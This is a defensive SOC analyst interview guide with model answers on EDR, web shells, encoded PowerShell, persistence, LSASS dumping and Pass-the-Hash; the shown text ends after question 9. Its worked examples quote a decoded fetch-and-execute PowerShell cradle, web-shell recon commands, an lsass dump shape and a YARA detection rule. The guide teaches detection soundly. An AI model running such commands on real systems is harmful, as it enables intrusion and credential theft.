# The Blue Team Files — SOC Analyst Interview Guide, Level 2 (L2)

## 24 L2 Questions Across 3 Battlegrounds: Endpoint, Identity and Cloud, Incident Response

### Who this is for

This guide is for L1 analysts who are ready to move to L2, and for anyone facing an L2 SOC interview. You already know what an alert is, what Event ID 4625 means, and how to close a false positive. The L2 interview checks something different.

### How L2 differs from L1

An L1 analyst triages: is this alert real, and who do I hand it to? An L2 analyst **owns the investigation**. In an L2 interview, you are tested on four things:

1. **Investigation:** you build the timeline yourself, from raw telemetry, across hosts and identities.
2. **Scoping:** you find out how far it spread: which hosts, which accounts, which data, since when.
3. **Containment decisions:** you recommend (and often execute) isolation, account disablement and blocks, and you weigh them against evidence loss and business impact.
4. **Detection tuning:** you turn what you learned into better rules, with fewer false positives and no new blind spots.

So every L2 question has a twist. The interviewer gives you a classic topic, then adds a constraint: the agent went silent, the business refuses isolation, the user approved the push. The twist is the real question.

### How to use this guide

Answer every question with the same four-step structure: **Define → Evidence → Example → Action**.

- **Define:** one or two plain sentences. What is it, and which ATT&CK technique is it?
- **Evidence:** which log, which Event ID, which field proves it. Name the field, not just the log.
- **Example:** one short, concrete case with a time, a host and a value.
- **Action:** what you decide, what you contain, who you tell, and what you tune afterwards.

Each of the 24 questions below has six parts: the question as an L2 interviewer asks it, a spoken model answer, a deeper explanation, a worked example, the follow-up trap, and a rehearsal checklist. Read the model answer aloud until it sounds like you, not like a script.

The 24 questions keep the topic order of the source question bank (source Q25–Q48), grouped into the same three sections of eight.

**Synthetic data policy:** every host, user, IP, domain, hash and time in this guide is invented for training. IPs come from documentation ranges (198.51.100.0/24, 203.0.113.0/24) and 10.x lab ranges. Domains end in `.example`. URLs are defanged (`hxxps://...[.]...`). Vendor names such as "ExampleEDR" and "ExampleBackup" are invented. Times are IST (UTC+05:30) unless marked UTC.

**Threshold policy:** every numeric threshold here is a **RECOMMENDED starting point to tune** in your own environment. None of them is a vendor-official value.

**Safety policy:** this is a defensive guide. Attacker tools are named only as detection shapes. There are no payloads, no credential-dumping commands, and no evasion instructions.

---

## Section A: Endpoint, Malware and MITRE ATT&CK (Q1–Q8)

---

### Q1. Antivirus vs EDR, and the agent that goes silent (source Q25)

**The question:**
"What is the difference between traditional antivirus and EDR? Now the twist: EDR raises a high-severity alert for a hidden PowerShell chain on a finance server. Ten minutes later, the agent on that server stops sending telemetry. What changes in your investigation?"

**Model answer:**
"Antivirus is mainly prevention at the file level. It uses signatures, reputation and heuristics to block known-bad files when they are written or run. EDR records continuously: process creation with command lines, parent-child chains, network connections, file and registry changes. It also gives me response actions: isolate the host, kill a process, pull a file. So antivirus answers 'is this file bad?', and EDR answers 'what did this host do, in what order, and what else did it touch?'

For the twist: a high alert followed by silence is not a sensor glitch until I prove it. Attackers with admin rights often stop or blind the agent. That is T1562.001, Impair Defenses: Disable or Modify Tools. I raise severity, check the last heartbeat and any tamper alert, then confirm from independent sources, such as the firewall, DNS and the Windows System log, whether the host is still alive. If it is alive but blind, I contain it at the network layer and escalate to IR."

**Explanation:**
- **What EDR actually records:** for each process, the image path, command line, parent image and command line, user, integrity level, hash and signer. Plus network connections, file writes, registry changes and module loads. This is why EDR can show a fileless attack where `powershell.exe` and `rundll32.exe` do all the work and no malicious file ever lands on disk.
- **The silence decision tree:**
  1. Compare the **last heartbeat time** with the alert time. Ten minutes after a high alert is a pattern, not chance.
  2. Look for **tamper evidence**: EDR tamper-protection alerts; System log **7036** showing the sensor service entering the stopped state; **7045** showing a new kernel driver service. A new driver right before silence suggests a vulnerable-driver attack (BYOVD).
  3. Ask: **is the host still talking?** Firewall, proxy and DNS logs for its IP after the silence. Traffic with no telemetry means it is alive and blind.
  4. Ask: **are other agents going silent at the same time?** Several silent agents point to a coordinated attack, often just before ransomware.
- **Benign look-alikes:** a planned reboot (System **1074** names the process and user that started a shutdown; **6006/6005** show the event log stopping and starting), an agent upgrade, a laptop going to sleep, a network outage. Check the change calendar before you call it hostile, but do not wait on that check to raise severity.
- **L1 vs L2:** an L1 answer says "EDR is better antivirus." An L2 answer names the telemetry fields, treats the telemetry gap itself as evidence, and has a containment plan that does not depend on the agent being alive. If EDR isolation is unavailable, the network team can block the switch port or add a firewall rule.

**Worked example:**
- **22:41:07** — EDR high alert on `FIN-SRV-03` (10.40.2.13): `cmd.exe` spawns `powershell.exe -nop -w hidden -enc ...` under `CORP\svc_reports`.
- **22:50:58** — System 7036: "ExampleEDR Sensor service entered the stopped state."
- **22:51:30** — Last EDR heartbeat. No change ticket exists for FIN-SRV-03 tonight.
- **22:53–23:05** — Firewall shows 10.40.2.13 opening TCP 443 to 203.0.113.77 every 60 seconds. The host is alive, beaconing, and blind.
- **Verdict:** defence evasion after malicious execution. Severity raised from High to Critical.
- **Action:** at 23:08 the network team blocks 10.40.2.13 at the firewall, except to the forensics jump host. `svc_reports` is disabled. A proxy hunt for 203.0.113.77 finds two more hosts, and both are contained. IR is paged at 23:10.

**Follow-up trap:**
"Can't we just reinstall the agent and carry on?" — **Not first.** The attacker who stopped it can stop it again, and a reinstall can overwrite evidence. Contain at the network layer, capture memory if possible, then restore the sensor as part of eradication.

**Checklist:**
- [ ] I can list five telemetry types EDR records and two response actions it offers.
- [ ] I can map "agent stopped by an attacker" to T1562.001.
- [ ] I can name three independent sources that prove a silent host is still alive.
- [ ] I know the benign look-alikes for silence: reboot (1074, 6006/6005), upgrade, sleep, outage.
- [ ] I have a containment option that works without the EDR agent.

---

### Q2. Suspicious parent-child chains and the web shell question (source Q26)

**The question:**
"Which parent-child process relationships worry you? Then the twist: on the public web server WEB-01, `w3wp.exe` spawned `cmd.exe` at 03:12. The application team says the app 'sometimes runs scripts'. How do you prove whether it is a web shell or a legitimate feature?"

**Model answer:**
"I worry about four families. First, Office or mail apps spawning script engines: `WINWORD.EXE` to `powershell.exe`, `EXCEL.EXE` to `mshta.exe`, `OUTLOOK.EXE` to `wscript.exe`. That is usually initial access. Second, server processes spawning shells: `w3wp.exe`, `sqlservr.exe` or a Java app server launching `cmd.exe`. Third, `services.exe` launching `cmd.exe /c` from a randomly named service, which is the PsExec-style lateral movement shape. Fourth, system binaries with the wrong parent or path: `svchost.exe` not started by `services.exe`, or running from `C:\Users\Public`. That is masquerading, T1036.

For WEB-01, the app team's statement is a hypothesis, not evidence. I check three things. Baseline: has this app pool spawned `cmd.exe` in the last 30 days, and with what command lines? Content: is the child running recon like `whoami` or `net group`? Origin: in the IIS log, is there a POST to an unusual page seconds before 03:12, and when was that page created? Recon commands, no baseline and a freshly created page means a web shell, T1505.003."

**Explanation:**
- **Fields to read on every process event:** `ParentImage`, `ParentCommandLine`, `Image`, `CommandLine`, `User`, `IntegrityLevel`, `CurrentDirectory`, `Hashes`, signer. On Sysmon this is Event 1; on native Windows it is 4688 (the command line needs the "include command line in process creation events" policy).
- **Expected parents:** `services.exe` → `svchost.exe`; `wininit.exe` → `lsass.exe` and `services.exe`. A `lsass.exe` with any other parent, or a second `lsass.exe`, is a strong red flag.
- **Web shell evidence chain:** the IIS W3C log gives `cs-method`, `cs-uri-stem`, `c-ip`, `sc-status` and time. Correlate the POST time with the process creation time, to the second. Then find the file: Sysmon 11 (FileCreate) in the web root shows when the page appeared and which process wrote it. If `w3wp.exe` wrote it, the attacker probably used an upload function.
- **Benign look-alikes:** some apps legitimately call `cmd.exe` for report generation or PDF conversion. The legitimate pattern is boring: the same command line every day, a signed child binary, and business hours. Build the baseline on the combination of parent, child and command-line pattern, not on the parent alone.
- **L1 vs L2:** L1 recites bad pairs. L2 proves a verdict using baseline, content and origin, and can explain the benign version of the same pair.

**Worked example:**
- **2026-12-08 23:40** — Sysmon 11: `w3wp.exe` creates `D:\inetpub\portal\uploads\img_cache.aspx`.
- **2026-12-09 03:11:58** — IIS log: `POST /uploads/img_cache.aspx` from 203.0.113.45, status 200.
- **03:12:01** — Sysmon 1 on WEB-01 (10.50.1.20): `w3wp.exe` (user `IIS APPPOOL\PortalPool`) → `cmd.exe /c whoami`.
- **03:12:09** — `cmd.exe /c net group "domain admins" /domain`.
- **Baseline:** zero `cmd.exe` children from PortalPool in 30 days.
- **Verdict:** web shell (T1505.003) followed by domain account discovery (T1087.002).
- **Action:** block 203.0.113.45 at the WAF, isolate WEB-01, preserve the web root and IIS logs, hunt for the `img_cache.aspx` hash on the other web nodes, and escalate to IR.

**Follow-up trap:**
"The child process is a signed Microsoft binary. Isn't it safe?" — **No.** Signed system binaries (LOLBins such as `mshta.exe` or `rundll32.exe`) are abused because they are trusted. Judge the path, parent, command line and context. A name and a signature alone mean nothing.

**Checklist:**
- [ ] I can name four suspicious parent-child families with one example each.
- [ ] I know the expected parents of `svchost.exe`, `lsass.exe` and `services.exe`.
- [ ] I can correlate an IIS POST with a process creation to the second.
- [ ] I can map web shell to T1505.003 and masquerading to T1036.
- [ ] I can describe what the benign version of an app-spawns-cmd chain looks like.

---

### Q3. Encoded PowerShell at scale, with half the logging missing (source Q27)

**The question:**
"You see `powershell.exe -nop -w hidden -enc <base64>` on 40 endpoints within three minutes. Walk me through your analysis. Twist: Script Block Logging (4104) is enabled on only half of those hosts."

**Model answer:**
"First the flags: `-nop` skips the profile, `-w hidden` hides the window, and `-enc` passes a Base64-encoded command. PowerShell expects that Base64 to decode to UTF-16LE text, so I decode it in an offline tool, Base64 then UTF-16LE, and I never run it. A quick tell: Base64 that starts with `SQBFAFgA` decodes to `IEX`, which means 'execute this string'. I keep decoding until there are no more layers, and I look for download cradles, `FromBase64String` and compression.

Then 4104. Where Script Block Logging is on, it records the script block as PowerShell actually compiles it, so I often see the second stage too. Where it is off, I use what I have: EDR or Sysmon 1 command lines, 4688 if command-line auditing is on, and proxy and DNS logs for the download. Then I scope: the same parent, the same account, the same URL across all 40 hosts. I map it to T1059.001 and T1027, and I state my confidence clearly, because half my evidence is weaker."

**Explanation:**
- **Why UTF-16LE matters:** if you decode only the Base64, you see letters separated by null bytes, and junior analysts think the output is broken. That `A`-every-other-character rhythm in the Base64 itself is a hint that the text is UTF-16LE.
- **Logging layers:** 4104 is in `Microsoft-Windows-PowerShell/Operational` and records script block text; 4103 is module logging. Recent PowerShell versions may log some suspicious-looking blocks as warnings even without full logging, but never rely on that.
- **What 40 hosts at once means:** either a legitimate deployment, or remote execution at scale. The parent decides. `ccmexec.exe` or a signed management agent in a maintenance window suggests deployment. `wmiprvse.exe` with a remote logon (4624 type 3) just before suggests WMI remote execution (T1047). Check which account ran it and from where.
- **Benign look-alikes:** configuration management and monitoring tools use `-enc` to avoid quoting problems. Their pattern: a signed parent, a service account that matches the tool, a stable decoded script, and the same schedule every week.
- **L1 vs L2:** L1 decodes the string. L2 decodes it, explains the logging coverage gap, scopes by parent and account, and files a follow-up to enable 4104 everywhere (via Group Policy) so the gap does not repeat.

**Worked example:**
- **2026-12-11 10:04:11–10:06:40** — 40 hosts (WS-HR-001 to WS-HR-040) run the same encoded command. Parent: `wmiprvse.exe`. Account: `CORP\it.deploy`.
- **Decoded (offline):** `IEX (New-Object Net.WebClient).DownloadString('hxxp://198.51.100.9/a.ps1')`.
- **Proxy:** 40 `GET /a.ps1` requests to 198.51.100.9, all status 200, in the same window.
- **4104 on the 21 hosts where it is on:** the second stage enumerates local admins and opens a connection back to 198.51.100.9 every 120 seconds.
- **4624 on the targets:** type 3 logons for `it.deploy` from 10.60.4.9. The real deployment server is 10.60.1.5.
- **Verdict:** malicious remote execution with a compromised deployment account. T1047, T1059.001, T1027.
- **Action:** block 198.51.100.9, disable `it.deploy`, isolate 10.60.4.9 as the likely patient zero, collect 4104 where present, and raise a change request to enable 4104 on the remaining 19 hosts.

**Follow-up trap:**
"Is every encoded PowerShell command malicious?" — **No.** Management tools use `-enc` legitimately. Check the parent, signer, account, timing, prevalence across the fleet, and above all, the decoded content.

**Checklist:**
- [ ] I can explain `-nop`, `-w hidden` and `-enc` in one breath.
- [ ] I can decode Base64 then UTF-16LE offline, and I know `SQBFAFgA` means `IEX`.
- [ ] I know 4104 (script block) vs 4103 (module) and where they are logged.
- [ ] I can name three fallback sources when 4104 is missing.
- [ ] I can tell a deployment from a lateral execution by parent and account.

---

### Q4. Persistence: finding it all, and deciding clean vs re-image (source Q28)

**The question:**
"Name the common Windows persistence mechanisms and how you detect each. Twist: you removed a malicious Run key from WS-FIN-014. The manager wants the laptop back in service today. How do you prove it is clean, or argue for a re-image?"

**Model answer:**
"The main mechanisms are: Registry Run keys and Startup folders, T1547.001, seen in Sysmon 13 and Sysmon 11. Scheduled tasks, T1053.005, seen in Security 4698. New services, T1543.003, seen in System 7045 and Security 4697. WMI event subscriptions, T1546.003, seen in Sysmon 19, 20 and 21. And new or backdoor accounts, T1136, seen in 4720 plus group changes in 4728 or 4732.

For the twist: removing the one thing I found does not prove the host is clean. I would compare a full autostart inventory with the golden image, check every mechanism I just listed for the attack window, and confirm what privilege the attacker had. If the attacker reached admin or SYSTEM, I recommend re-imaging and resetting credentials. I cannot prove a negative on a host where the attacker could change anything. I would give the manager a time estimate for the re-image, not a guess about cleanliness."

**Explanation:**

| Mechanism | ATT&CK | Primary evidence | Prerequisite |
|---|---|---|---|
| Run keys / Startup folder | T1547.001 | Sysmon 13 (value set), Sysmon 11 (file create) | Sysmon rules scoped to autostart paths |
| Scheduled task | T1053.005 | Security 4698; TaskScheduler/Operational 106 | "Audit Other Object Access Events" for 4698 |
| New service | T1543.003 | System 7045; Security 4697 | 4697 needs "Audit Security System Extension" |
| WMI event subscription | T1546.003 | Sysmon 19, 20, 21 | Sysmon WMI events enabled |
| New account | T1136 | 4720; 4728 / 4732 for group adds | Account management auditing |

- **Per-user Run keys** show up in Sysmon 13 as `HKU\<SID>\...\Run`, not as `HKCU`. Hunt both forms.
- **Decision rule (RECOMMENDED):** clean in place only if all of these are true: the attacker stayed at user level, the root cause is known, the full autostart sweep matches the baseline, and no credential access was seen. Otherwise, re-image.
- **Benign look-alikes:** OneDrive and Teams updaters in HKCU Run, backup and inventory agents as tasks, SCCM and Intune services. They are signed, they live in standard paths, and they are present on most of the fleet.
- **L1 vs L2:** L1 lists mechanisms. L2 lists the audit prerequisites, sweeps all mechanisms, and makes a defensible clean-or-re-image call.

**Worked example:**
- **2026-12-10 09:20** — Sysmon 13 on WS-FIN-014 (10.40.7.14), user `r.iyer`: `HKU\S-1-5-21-...-1104\...\CurrentVersion\Run\OneDriveSync` → `C:\Users\r.iyer\AppData\Local\Temp\odsync.exe` (unsigned).
- **11:05** — Run value removed and file quarantined.
- **11:30** — Sweep. Security 4698 at **09:22**: task `\Microsoft\Windows\UpdateOrchestrator\RefreshCache`, action `C:\ProgramData\odsync.exe`, principal `SYSTEM`. The real UpdateOrchestrator folder has no task by that name on the golden image.
- **Verdict:** a SYSTEM-level task means the attacker had admin rights. Clean in place is not defensible.
- **Action:** re-image WS-FIN-014; reset `r.iyer` and any account that logged on to the laptop in the attack window; hunt for `odsync.exe` by hash across the fleet.

**Follow-up trap:**
"You removed the malware. Is the host clean?" — **Not until all persistence is found and removed, and you know the privilege level.** With admin-level compromise, most teams re-image.

**Checklist:**
- [ ] I can map five persistence mechanisms to ATT&CK IDs and Event IDs.
- [ ] I know which audit policy each Event ID depends on.
- [ ] I know per-user Run keys appear under `HKU\<SID>` in Sysmon 13.
- [ ] I can state my clean-vs-re-image decision rule in two sentences.
- [ ] I can spot a masqueraded task name in a real system folder path.

---

### Q5. LSASS access, and the exclusion that became a blind spot (source Q29)

**The question:**
"How do you detect credential dumping from LSASS? Twist: the Sysmon 10 source process has a valid signature from a real admin-tools publisher, but it runs from `C:\Users\Public\tools\`. Your EDR also has an exclusion for that publisher's tools. What do you do?"

**Model answer:**
"Credential dumping from LSASS is T1003.001. The attacker reads `lsass.exe` memory to collect credential material for everyone signed in. My main evidence is Sysmon 10, ProcessAccess: `TargetImage` is `lsass.exe`, and `GrantedAccess` includes the memory-read right, for example `0x1010` or `0x1410`, from a source that is not an approved security tool. I also watch process creation for known dump shapes, such as `rundll32.exe` loading `comsvcs.dll` with its MiniDump export, or a dump utility targeting lsass. And I watch Sysmon 11 for new `.dmp` files in temp or public folders.

For the twist: signed does not mean approved. Attackers bring legitimately signed admin tools because they pass reputation checks. A user-writable path like `C:\Users\Public` is not where an approved tool lives. So this exclusion is a blind spot. I escalate, isolate the host, and treat every credential cached on it as compromised. Then I ask for the exclusion to be narrowed to full path plus signer plus hash."

**Explanation:**
- **Reading the access mask:** `0x0010` is PROCESS_VM_READ (read memory). `0x0400` is PROCESS_QUERY_INFORMATION. `0x1000` is PROCESS_QUERY_LIMITED_INFORMATION. So `0x1410` = `0x1000 + 0x0400 + 0x0010`: query plus memory read. A mask of only `0x1000` is usually harmless querying.
- **Other fields:** `SourceImage`, `SourceUser`, `CallTrace`. A `CallTrace` containing `UNKNOWN` points to code running from memory that is not backed by a file on disk, which suggests injection.
- **Benign look-alikes:** AV and EDR agents, backup agents and Windows Error Reporting (`WerFault.exe`, which can create an LSASS dump if lsass crashes). They are normal only from their real, signed, protected paths.
- **Scoping the credential exposure:** list every account with an interactive (type 2), RDP (type 10) or cached logon on that host in the recent window. Privileged accounts come first. Then hunt for 4624 events using those accounts from new sources after the dump time.
- **L1 vs L2:** L1 says "alert on lsass access". L2 reads the mask, challenges the exclusion, and scopes the stolen credentials.

**Worked example:**
- **2026-12-12 16:10** — 4624 type 10 (RDP) on WS-ENG-031 (10.40.9.31) for `d.menon` from 10.40.3.77.
- **16:22:05** — Sysmon 10: `SourceImage C:\Users\Public\tools\pd64.exe` (valid signature, admin-tools publisher), `TargetImage C:\Windows\System32\lsass.exe`, `GrantedAccess 0x1410`.
- **16:22:07** — Sysmon 11: `C:\Users\Public\tools\l.dmp`, 48 MB.
- **Logons on this host, last 7 days:** `d.menon`, and `adm.k.shah` (helpdesk admin, RDP two days earlier, session never signed out).
- **Verdict:** credential dumping, T1003.001. The EDR vendor exclusion stopped the block.
- **Action:** isolate WS-ENG-031; reset `d.menon` and `adm.k.shah`; hunt 4624 for `adm.k.shah` after 16:22 from any new source; narrow the EDR exclusion to the publisher's binaries under `C:\Program Files\` with a pinned hash.

**Follow-up trap:**
"Which controls reduce this risk?" — **Credential Guard, LSA Protection (RunAsPPL), removing local admin rights, and LAPS.** Also train admins to sign out of RDP sessions instead of just disconnecting them.

**Checklist:**
- [ ] I can break `0x1410` into its three access rights.
- [ ] I can name four benign LSASS openers, including `WerFault.exe`.
- [ ] I can explain why "signed" is not "approved", using the path.
- [ ] I can scope exposed credentials by logon type on the host.
- [ ] I can name four LSASS hardening controls.

---

### Q6. Static vs dynamic analysis, and the public sandbox request (source Q30)

**The question:**
"Explain static versus dynamic malware analysis. Twist: a suspicious `invoice_Q4.xlsm` arrived from a client law firm. Your manager says, 'Just upload it to a public sandbox now.' What do you do?"

**Model answer:**
"Static analysis looks at the file without running it: SHA-256 hash, real file type from the magic bytes, strings, macros, PE headers and imports, packing, and YARA matches. Dynamic analysis runs it in an isolated sandbox and watches its behaviour: process tree, network callbacks, files and registry changes, and dropped payloads.

For the twist, I push back politely. This file came from a law firm, so it may contain privileged client information. Uploading it to a public sandbox can expose that data to every platform subscriber, and attackers watch those platforms to see if their sample has been found. So I check reputation by hash first, which costs nothing and leaks nothing. Then I extract the macro statically, and I detonate it in our internal sandbox, or I escalate to the malware team. Whatever I learn, URLs, domains, dropped hashes, becomes a hunt across email, proxy and EDR. That gives the manager an answer fast, without a data leak."

**Explanation:**
- **Static checklist for an Office file:** hash; does the extension match the file type; is there a VBA project; does it have auto-run entry points such as `Workbook_Open` or `AutoOpen`; are there URLs, IPs or encoded blobs in the macro text.
- **Static checklist for an executable:** imports such as `VirtualAlloc`, `WriteProcessMemory`, `CreateRemoteThread` (an injection shape); high section entropy (packing); compile timestamp; signer.
- **Sandbox limits:** malware can sleep, check for virtual machines, or need a specific user action. A clean sandbox report is not proof of benign.
- **A defensive YARA example** for the macro text your extraction tool produces:

```yara
rule Macro_AutoOpen_With_Download
{
  strings:
    $open1 = "Workbook_Open" ascii nocase
    $open2 = "AutoOpen" ascii nocase
    $dl = "URLDownloadToFile" ascii nocase
  condition:
    1 of ($open*) and $dl
}
```

- **Pyramid of Pain:** a hash is the easiest indicator for the attacker to change. The behaviour (Excel spawning `rundll32.exe`) lasts longer. Hunt for both.
- **L1 vs L2:** L1 knows the two definitions. L2 protects data while analysing, and turns the results into a scoped hunt.

**Worked example:**
- **2026-12-14 11:02** — `billing@lawfirm-partners.example` sends `invoice_Q4.xlsm` to `ap@corp.example` and three others. SHA-256 `9f2c...e71a` (synthetic) has no reputation hits.
- **Static:** a `Workbook_Open` macro, and the string `hxxps://cdn-files[.]example/q4.dat`.
- **Internal sandbox:** `EXCEL.EXE` → `rundll32.exe %TEMP%\q4.dat`; DNS for `cdn-files[.]example` resolves to 203.0.113.61.
- **Hunt:** one recipient opened it. EDR on WS-AP-007 shows the same `EXCEL.EXE` → `rundll32.exe` chain at 11:19.
- **Verdict:** true positive, T1566.001 followed by T1218.011 (Rundll32).
- **Action:** isolate WS-AP-007, purge the email from all four mailboxes, block the domain and IP, add the macro behaviour to detection.

**Follow-up trap:**
"The sandbox says clean. Can we close it?" — **No.** Malware can detect sandboxes or wait. Combine the static findings, the context (an unexpected invoice with a macro) and fleet telemetry before closing.

**Checklist:**
- [ ] I can list five static checks and four dynamic observations.
- [ ] I can explain two reasons not to upload to a public sandbox.
- [ ] I always check reputation by hash first.
- [ ] I know why a clean sandbox report is not a verdict.
- [ ] I turn every analysis into IOCs and a fleet hunt.

---

### Q7. MITRE ATT&CK mapping as a gap-finding tool (source Q31)

**The question:**
"Explain MITRE ATT&CK and map a short attack to it. Twist: now use your mapping to tell me where our detection gaps are."

**Model answer:**
"ATT&CK is a knowledge base of adversary behaviour. Tactics are the why, the goal, such as Persistence or Lateral Movement. The Enterprise matrix has 14 tactics. Techniques and sub-techniques are the how, such as T1566.001, a phishing attachment. Procedures are the specific ways real groups do it.

A typical chain: a phishing attachment, T1566.001; a macro launches PowerShell, T1059.001; a Run key for persistence, T1547.001; an LSASS dump, T1003.001; RDP to a server, T1021.001; then encryption, T1486.

For gaps, I ask four questions at each step. Do we collect the telemetry? Does a rule use it? Has the rule been tested with a safe simulation? Does someone triage the alert? A technique only counts as covered when all four answers are yes. Mapping the chain this way turns a colourful heatmap into a short, ordered to-do list."

**Explanation:**
- **One technique, several tactics:** T1547.001 sits under both Persistence and Privilege Escalation. Tag by the attacker's goal in this incident.
- **Coverage is per procedure:** a rule that catches `vssadmin delete shadows` does not catch shadow deletion through WMI. Covering one procedure does not mean covering the whole technique.
- **The four-rung coverage test:** telemetry → rule → tested → triaged. Many SOCs stop at rung one or two and still colour the cell green.
- **Prioritise gaps** that sit late in the chain and have high impact (Credential Access, Lateral Movement, Impact), and gaps where the telemetry already exists, because those are cheap to close.
- **L1 vs L2:** L1 maps alerts to IDs. L2 uses the map to find, rank and close gaps.

**Worked example — the coverage review of one chain:**

| Time | Step | Technique | Telemetry | Rule | Tested | Status |
|---|---|---|---|---|---|---|
| 09:02 | Phishing attachment | T1566.001 | Email gateway | Yes | Yes | Covered |
| 09:05 | Macro → PowerShell | T1059.001 | 4104, Sysmon 1 | Yes | Yes | Covered |
| 09:07 | Run key | T1547.001 | Sysmon 13 | No | No | **Gap: rule** |
| 11:40 | LSASS access | T1003.001 | Sysmon 10 not forwarded | No | No | **Gap: telemetry** |
| 12:15 | RDP to server | T1021.001 | 4624 type 10 | External only | Partly | **Gap: logic** |
| 14:30 | Encryption | T1486 | EDR behaviour | Yes | Yes | Covered |

**Verdict:** three gaps. **Action:** forward Sysmon 10 first (highest impact), write the Run-key rule next (telemetry already exists), and extend the RDP rule to internal workstation-to-server logons.

**Follow-up trap:**
"Does 100% ATT&CK coverage mean we are secure?" — **No.** A green cell often means one procedure is covered, not the technique. A heatmap is a planning tool, not a guarantee.

**Checklist:**
- [ ] I can define tactic, technique, sub-technique and procedure in one line each.
- [ ] I can map a six-step chain from phishing to encryption with correct IDs.
- [ ] I can explain the four-rung coverage test.
- [ ] I can name one technique that sits under two tactics.
- [ ] I can rank gaps by impact and by cost to close.

---

### Q8. Ransomware precursors: the hour before encryption (source Q32)

**The question:**
"What are the early warning signs of ransomware before encryption? Twist: it is Friday, 18:05. AdFind and an unknown remote-management tool appear on two servers. No encryption yet. What do you do in the next 60 minutes?"

**Model answer:**
"Ransomware operators usually spend hours to days inside first. The early signs are discovery, like AdFind, `net group "domain admins" /domain` and network scanners. Then credential dumping, unexpected remote-management tools, mass SMB or RDP logons from one account, and data staging and upload. The final signals are recovery inhibition, T1490: shadow copy deletion with `vssadmin` or `wmic`, `bcdedit` disabling recovery, and backup services being stopped.

For the twist, I treat this as pre-ransomware and critical. Friday evening is a common launch window. In the first 15 minutes I page IR on-call, identify the account that ran AdFind, and check whether the remote tool is on our sanctioned list. If not, I recommend isolating both servers and disabling the account. In the next 30 minutes I scope: where else did that account log on, is the same tool installed elsewhere, and are there any T1490 commands anywhere. Then I confirm with the backup team that immutable or offline copies exist and that compromised accounts cannot reach the backup console."

**Explanation:**
- **Precursor map:** AdFind and `net group` (T1087.002 account discovery, T1482 domain trust discovery); scanners (T1046); remote-access tools (T1219); credential dumping (T1003); staging and archiving (T1074, T1560.001); upload to cloud storage (T1567.002). Final stage: T1490 (inhibit recovery), T1489 (service stop), T1486 (encryption).
- **Evidence:** Sysmon 1 / 4688 for tool execution; 7045 for the remote-tool service install; 4624 type 3 bursts from one source; Sysmon 3 for many SMB (TCP 445) connections.
- **Benign look-alikes:** IT may run `net group` during audits; sanctioned remote-support tools exist. AdFind on a server, run by a service account, with output written to a staging folder, is rarely legitimate. Check the sanctioned-tools list and change tickets.
- **Why speed matters:** once encryption starts, the response is damage control. Before it, you can still stop the attack completely.
- **L1 vs L2:** L1 recognises shadow copy deletion. L2 acts on the precursors, before the final stage.

**Worked example:**
- **18:05** — FS-02 (10.70.1.12): `adfind.exe` runs as `CORP\svc_scan`; output written to `C:\PerfLogs\ad.txt`.
- **18:09** — System 7045 on DB-04 (10.70.1.24): service "RemoteSupportAgent", image `C:\ProgramData\rsa\agent.exe`. It is not on the sanctioned list.
- **18:12** — IR on-call paged.
- **18:20** — 4624 type 3 for `svc_scan` on 14 servers in 6 minutes from 10.70.1.12.
- **18:35** — FS-02 and DB-04 isolated; `svc_scan` disabled after IR approval.
- **18:50** — The backup team confirms immutable snapshots, and that the backup console uses separate admin accounts.
- **19:10** — Hunt: no T1490 commands found yet. The same agent hash is found on one more server, which is contained.
- **Verdict:** a pre-encryption intrusion, stopped. Investigation continues into how `svc_scan` was compromised.

**Follow-up trap:**
"Ransomware is detected on one host. Do you only isolate that host?" — **No.** By the time encryption starts, operators usually hold domain-level access. Assume broader compromise and scope by account and tool.

**Checklist:**
- [ ] I can list five precursors and three final-stage T1490 signals.
- [ ] I can map AdFind, remote tools and staging to ATT&CK IDs.
- [ ] I have a minute-by-minute plan for the first hour.
- [ ] I always confirm backups are immutable or offline and separated.
- [ ] I scope by account, tool hash and SMB fan-out, not just by host.

---

## Section B: Identity, Cloud and Detection Engineering (Q9–Q16)

---

### Q9. Pass-the-Hash and Pass-the-Ticket in a noisy NTLM estate (source Q33)

**The question:**
"Explain Pass-the-Hash and Pass-the-Ticket. Twist: NTLM is still common in our estate. How do you separate Pass-the-Hash from normal NTLM logons, and when does a KRBTGT reset come into the picture?"

**Model answer:**
"Pass-the-Hash, T1550.002, means the attacker uses a stolen NTLM hash to log on without knowing the password. On the target, I see 4624 logon type 3 with the NTLM authentication package from an unexpected source. On the source machine, a classic shape is 4624 logon type 9, NewCredentials, with logon process `seclogo`. Pass-the-Ticket, T1550.003, means a stolen Kerberos ticket is reused. Signs include service ticket requests, 4769, from a host where that account never requested a TGT, 4768.

To separate PtH from normal NTLM, I baseline per account: which hosts normally use NTLM for this account. A privileged account using NTLM from a workstation, or one source logging on to many servers in minutes, stands out. KRBTGT comes in only if the KRBTGT hash may be exposed: after DCSync, a domain controller compromise, or a stolen copy of the AD database. Then I reset KRBTGT twice, waiting at least the maximum ticket lifetime between resets, which is 10 hours by default."

**Explanation:**
- **Correlate both sides:** the type 9 event on the source shows the logged-on user and, in the network-account fields, the identity used outbound. The type 3 NTLM events on targets show where it landed. The domain controller's 4776 (NTLM credential validation) helps fill gaps.
- **Overpass-the-hash shape:** a 4768 TGT request with ticket encryption type `0x17` (RC4) for an account that normally uses AES. It is a hash being converted into a Kerberos ticket.
- **Golden Ticket (T1558.001):** a TGT forged with the KRBTGT hash. Look for 4769 with no matching 4768, unusual ticket lifetimes, and accounts that do not exist. The double reset is needed because AD keeps the previous KRBTGT key as valid; one reset leaves the old key working.
- **Benign look-alikes:** `runas /netonly` by admins also creates type 9 with `seclogo`; legacy apps, printers and NAS devices use NTLM all day. The baseline per account and per source is what separates them.
- **L1 vs L2:** L1 defines the attacks. L2 joins source-side and target-side evidence and knows when KRBTGT is, and is not, part of the fix.

**Worked example:**
- **2026-12-15 02:14:03** — WS-OPS-022 (10.40.5.22): 4624 type 9, logon process `seclogo`, logged-on user `a.verma`, network account `adm.p.nair`.
- **02:15–02:19** — 4624 type 3, package NTLM, account `adm.p.nair`, from 10.40.5.22, on 9 servers.
- **Baseline:** `adm.p.nair` normally uses Kerberos only, from the admin workstation 10.10.0.5. `a.verma` never uses runas.
- **Verdict:** Pass-the-Hash with a privileged account's hash, T1550.002, plus lateral movement.
- **Action:** isolate WS-OPS-022; reset `adm.p.nair`; review all 9 servers for activity after 02:15; investigate how the hash was taken on the source host. No DCSync or DC access is seen, so no KRBTGT reset yet.

**Follow-up trap:**
"Does resetting the user's password stop Pass-the-Hash?" — **Yes, for that hash,** because a new password creates a new hash. But Kerberos tickets that were already issued stay valid until they expire, so also end that account's sessions.

